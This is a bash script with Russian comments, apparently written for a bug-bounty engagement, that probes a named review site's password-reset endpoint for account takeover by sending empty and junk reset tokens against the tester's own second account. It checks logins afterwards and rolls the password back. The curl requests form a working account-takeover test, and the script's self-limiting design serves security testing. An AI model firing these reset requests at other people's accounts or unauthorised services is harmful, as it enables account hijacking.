#!/usr/bin/env bash
# reset_token_own.sh — проверка валидации токена на СВОЁМ email (ACC2).
#
# Риск: если шаг 2 не проверяет токен, пароль ACC2 реально сменится.
# Поэтому:
#   * шлём заведомо невалидный пароль-маркер "Zz9!" (легко заметить, что он применился);
#   * сразу после — проверяем, чем логинится ACC2 (старый пароль из .env);
#   * если маркер применился -> откат через user/update-password (JWT ещё жив).
#
# ATO-критерий: «пустой/мусорный токен принимается» = сброс пароля любого аккаунта.
#
# Usage: bash _tools/reset_token_own.sh   (читать ./.ai-out/reset_own.log)
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
T2="$MR_ACC2_JWT"
EM="$MR_ACC2_EMAIL"
PW="$MR_ACC2_PASSWORD"
PAUSE=2.0
BOGUS="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"

login_check() { # login_check <label> <password>
  local label="$1" pass="$2" code
  code=$(curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Type: application/json' \
    -d "{\"LoginForm\":{\"email\":\"$EM\",\"password\":\"$pass\"}}" \
    "$API/user/login" -o /tmp/lc.json -w '%{http_code}')
  printf '    login %-18s http=%s %s\n' "$label" "$code" "$(head -c 120 /tmp/lc.json | tr -d '\n')"
  sleep $PAUSE
}

echo "=== RESET TOKEN - OWN EMAIL $(date -Is) ==="
echo "email: $EM"

echo
echo "### 0. Состояние ДО: логин старым паролем (контроль)"
login_check "old" "$PW"

echo
echo "### 1. Шаг 2 сброса: ПУСТОЙ токен + маркерный пароль Zz9!"
printf -- '--- %-42s ' "R1 token=&password=Zz9!"
curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Length: 0' \
  "$API/user/forgot-password?token=&email=$EM&password=Zz9%21" -o /tmp/r1.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/r1.json)"
sleep $PAUSE

echo
echo "### 2. Шаг 2 сброса: МУСОРНЫЙ токен + маркерный пароль Zz9!"
printf -- '--- %-42s ' "R2 token=bogus&password=Zz9!"
curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Length: 0' \
  "$API/user/forgot-password?token=$BOGUS&email=$EM&password=Zz9%21" -o /tmp/r2.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/r2.json)"
sleep $PAUSE

echo
echo "### 3. ПРОВЕРКА: чем логинится ACC2 после попыток"
login_check "old" "$PW"
login_check "marker Zz9!" "Zz9!"

echo
echo "### 4. Откат через update-password (JWT ещё жив)"
printf -- '--- %-42s ' "update-password (old -> old)"
curl -s -m 40 -g -X POST -H "Authorization: Bearer $T2" -H "$H_BB" \
  -F "UpdatePasswordForm[old_password]=$PW" \
  -F "UpdatePasswordForm[password]=$PW" \
  -F "UpdatePasswordForm[password_confirm]=$PW" \
  "$API/user/update-password" -o /tmp/r4.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/r4.json)"
sleep $PAUSE

echo
echo "### 5. Финальная проверка логина"
login_check "old" "$PW"
login_check "marker Zz9!" "Zz9!"

echo
echo "=== END ==="
echo "ATO подтверждён, если R1 или R2 = 200 И логин маркером Zz9! работает."
echo "Если R1/R2 = 400 «Неверный токен» -> валидация есть, ATO нет."
